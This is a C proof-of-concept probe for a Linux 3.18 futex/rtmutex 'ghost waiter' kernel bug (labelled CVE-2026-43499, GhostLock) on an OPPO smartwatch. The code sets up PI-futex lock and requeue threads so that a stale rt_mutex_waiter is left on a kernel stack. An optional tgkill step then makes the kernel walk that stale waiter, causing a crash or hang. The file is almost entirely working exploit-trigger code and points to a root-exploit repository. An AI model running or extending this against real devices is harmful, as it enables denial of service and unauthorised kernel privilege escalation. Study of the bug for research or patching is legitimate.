/*
 * ghost318_probe.c - armv7 probe for the 3.18 rtmutex/futex ghost-waiter bug
 * (CVE-2026-43499 / GhostLock) on the OPPO Watch OW19W2 (3.18.107).
 *
 * Trigger sequence (from giannoccarol/root-key1 ghost32_tcp.c):
 *   waiter: LOCK_PI(chain) -> WAIT_REQUEUE_PI(wait -> target, 600ms)
 *   owner : LOCK_PI(target) -> LOCK_PI(chain)  [blocks]
 *   main  : CMP_REQUEUE_PI(wait, val=1, timeout=1, target, cmp=0)
 * Expected on a vulnerable 3.18:
 *   CMP_REQUEUE_PI returns -EDEADLK and the waiter's wait times out
 *   (-ETIMEDOUT) via handle_early_requeue_pi_wakeup(), skipping
 *   rt_mutex_finish_proxy_lock(); its pi_blocked_on is left pointing at the
 *   stale rt_mutex_waiter on its kernel stack.
 *
 * Optional: tgkill(owner, SIGUSR1) to interrupt the owner's blocked LOCK_PI
 * and make the kernel walk that stale waiter (observe crash / hang).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

static volatile uint32_t f_wait, f_pi_target, f_pi_chain;
static volatile int waiter_ready, owner_started, waiter_waiting, waiter_done;
static volatile int32_t waiter_ret = -999, requeue_ret = -999;
static volatile int32_t requeue_errno = -1;
static volatile int32_t waiter_errno = -1;
static volatile int32_t owner_tid = -1, waiter_tid = -1;
static volatile int32_t w_lock_ret = -999, w_lock_errno = -1;
static volatile int32_t o_lock1_ret = -999, o_lock1_errno = -1;
static volatile int32_t o_lock2_ret = -999, o_lock2_errno = -1;
static volatile int do_tgkill = 0;

static long futex6(uint32_t *u, int op, uint32_t val, void *to, uint32_t *u2, uint32_t v3) {
    return syscall(__NR_futex, u, op, val, to, u2, v3);
}

static void on_sigusr1(int s) { (void)s; }

static void *waiter_thread(void *arg) {
    (void)arg;
    waiter_tid = (int32_t)syscall(__NR_gettid);
    long r = futex6(&f_pi_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
    w_lock_errno = errno; w_lock_ret = (int32_t)r;
    waiter_ready = 1;
    while (!owner_started) { }
    waiter_waiting = 1;
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_nsec += 30000000L;
    if (ts.tv_nsec >= 1000000000L) { ts.tv_nsec -= 1000000000L; ts.tv_sec += 1; }
    long r2 = futex6(&f_wait, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, &ts, &f_pi_target, 0);
    waiter_errno = errno;
    waiter_ret = (int32_t)r2;
    waiter_done = 1;
    /* No syscalls from here on: the stale rt_mutex_waiter lives in this
     * thread's kernel stack and must survive. */
    for (;;) { __asm__ volatile("" ::: "memory"); }
    return NULL;
}

static void *owner_thread(void *arg) {
    (void)arg;
    owner_tid = (int32_t)syscall(__NR_gettid);
    long r = futex6(&f_pi_target, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
    o_lock1_errno = errno; o_lock1_ret = (int32_t)r;
    while (!waiter_ready) { }
    owner_started = 1;
    /* Blocks on the waiter-held chain lock. */
    long r2 = futex6(&f_pi_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
    o_lock2_errno = errno; o_lock2_ret = (int32_t)r2;
    for (;;) { __asm__ volatile("" ::: "memory"); }
    return NULL;
}

int main(int argc, char **argv) {
    setbuf(stdout, NULL);
    if (argc > 1 && argv[1][0] == '1') do_tgkill = 1;
    printf("[*] ghost318_probe start uid=%d tgkill=%d\n", getuid(), do_tgkill);

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_sigusr1;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGUSR1, &sa, NULL);

    pthread_t thw, tho;
    pthread_create(&thw, NULL, waiter_thread, NULL);
    pthread_create(&tho, NULL, owner_thread, NULL);

    while (!(waiter_waiting && owner_started)) usleep(500);
    usleep(5000);

    errno = 0;
    requeue_ret = (int32_t)futex6(&f_wait, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG,
                                  1 /*nr_wake*/, (void *)1 /*nr_requeue*/,
                                  &f_pi_target, 0 /*cmp val*/);
    requeue_errno = errno;
    printf("[M] CMP_REQUEUE_PI ret=%d errno=%d\n", requeue_ret, requeue_errno);

    for (int i = 0; i < 4000 && !waiter_done; i++) usleep(1000);
    printf("[M] waiter_ret=%d waiter_errno=%d (expect 110 ETIMEDOUT) requeue_ret=%d (expect -35 EDEADLK)\n",
           waiter_ret, waiter_errno, requeue_ret);
    printf("[M] waiter_tid=%d owner_tid=%d w_lock=%d/%d o_lock1=%d/%d o_lock2=%d/%d\n",
           waiter_tid, owner_tid, w_lock_ret, w_lock_errno, o_lock1_ret, o_lock1_errno, o_lock2_ret, o_lock2_errno);

    if (requeue_errno != 35) {
        printf("[M] no EDEADLK this attempt\n");
        return 0;
    }
    printf("[M] EDEADLK: ghost waiter established\n");
    if (!do_tgkill) {
        for (;;) sleep(1);
    }

    errno = 0;
    int k = syscall(__NR_tgkill, getpid(), (pid_t)owner_tid, SIGUSR1);
    int ke = errno;
    printf("[M] tgkill ret=%d errno=%d\n", k, ke);
    usleep(300000);
    printf("[M] after tgkill: still alive uid=%d\n", getuid());
    return 0;
}




